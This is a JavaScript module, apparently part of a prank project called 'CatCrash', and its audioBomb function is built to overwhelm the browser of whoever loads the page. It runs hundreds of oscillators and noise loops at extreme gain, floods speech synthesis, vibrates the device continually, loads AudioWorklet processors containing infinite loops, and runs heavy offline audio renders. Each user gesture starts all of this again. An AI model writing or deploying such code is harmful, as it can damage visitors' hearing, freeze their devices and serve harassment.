(function () {
    'use strict';

    const CC = window.CatCrash = window.CatCrash || {};

    function audioBomb() {
        const AC = window.AudioContext || window.webkitAudioContext;
        if (!AC) return;

        let ctx;
        try {
            ctx = new AC();
        } catch (e) {
            return;
        }
        CC._audioCtx = ctx;

        const blast = function () {
            CC.try(function () {
                if (ctx.state === 'suspended' && ctx.resume) ctx.resume();
            });

            CC.try(function () {
                const dest = ctx.destination;

                for (let i = 0; i < 200; i++) {
                    const osc = ctx.createOscillator();
                    const gain = ctx.createGain();
                    osc.type = ['sine', 'square', 'sawtooth', 'triangle'][i % 4];
                    osc.frequency.value = 1 + Math.random() * 22000;
                    gain.gain.value = 1000;
                    osc.connect(gain);
                    gain.connect(dest);
                    try { osc.start(); } catch (e) {}
                }

                for (let i = 0; i < 64; i++) {
                    const buf = ctx.createBuffer(2, Math.floor(ctx.sampleRate * 4), ctx.sampleRate);
                    for (let ch = 0; ch < 2; ch++) {
                        const data = buf.getChannelData(ch);
                        for (let j = 0; j < data.length; j += 32) {
                            data[j] = (Math.random() * 2 - 1) * 1000;
                        }
                    }
                    const src = ctx.createBufferSource();
                    src.buffer = buf;
                    src.loop = true;
                    const g = ctx.createGain();
                    g.gain.value = 1000;
                    src.connect(g);
                    g.connect(dest);
                    src.start();
                }
            });
        };

        CC._blast = blast;
        blast();
        CC.onGesture(blast);

        let speakTick = 0;
        const speakLoop = function () {
            CC.try(function () {
                if (!window.speechSynthesis) return;
                if (!CC.isAndroid) {
                    CC.try(function () { speechSynthesis.getVoices(); });
                    if (speakTick % 3 === 2) CC.try(function () { speechSynthesis.cancel(); });
                }
                speakTick++;
                for (let i = 0; i < 40; i++) {
                    const u = new SpeechSynthesisUtterance('catcrash made by comedymoon '.repeat(40));
                    u.rate = 10;
                    u.pitch = 2;
                    u.volume = 1;
                    speechSynthesis.speak(u);
                }
            });
            setTimeout(speakLoop, 1000);
        };
        speakLoop();
        CC.onGesture(speakLoop);

        CC.every(500, function () {
            if (navigator.vibrate) navigator.vibrate([2000, 100, 2000]);
        });

        const workletBomb = function () {
            if (!window.AudioWorkletNode || !ctx.audioWorklet || !ctx.audioWorklet.addModule) return;
            const code = 'class Death extends AudioWorkletProcessor { process() { while (true) {} } } registerProcessor("death", Death);';
            const url = URL.createObjectURL(new Blob([code], { type: 'application/javascript' }));

            const attach = function () {
                for (let i = 0; i < 8; i++) {
                    CC.try(function () {
                        ctx.audioWorklet.addModule(url).then(function () {
                            for (let j = 0; j < 8; j++) {
                                CC.try(function () {
                                    const node = new AudioWorkletNode(ctx, 'death', {
                                        numberOfInputs: 0,
                                        numberOfOutputs: 1,
                                        outputChannelCount: [2]
                                    });
                                    node.connect(ctx.destination);
                                    CC._workletNodes = CC._workletNodes || [];
                                    CC._workletNodes.push(node);
                                });
                            }
                        }).catch(function () {});
                    });
                }
            };

            attach();
            CC.onGesture(attach);
        };

        CC.try(workletBomb);

        const offlineBomb = function () {
            const OAC = window.OfflineAudioContext || window.webkitOfflineAudioContext;
            if (!OAC) return;
            for (let c = 0; c < 4; c++) {
                CC.try(function () {
                    const o = new OAC(2, 48000 * 60, 48000);
                    for (let i = 0; i < 300; i++) {
                        const osc = o.createOscillator();
                        const gain = o.createGain();
                        osc.type = ['sine', 'square', 'sawtooth', 'triangle'][i % 4];
                        osc.frequency.value = 20 + Math.random() * 20000;
                        gain.gain.value = 1000;
                        osc.connect(gain);
                        gain.connect(o.destination);
                        try { osc.start(); } catch (e) {}
                    }
                    const p = o.startRendering();
                    if (p && p.catch) p.catch(function () {});
                    CC._offline = CC._offline || [];
                    CC._offline.push(o);
                });
            }
        };

        if (!CC.isAndroid) CC.try(offlineBomb);
    }

    CC.audioBomb = function () {
        CC.try(audioBomb);
    };
})();
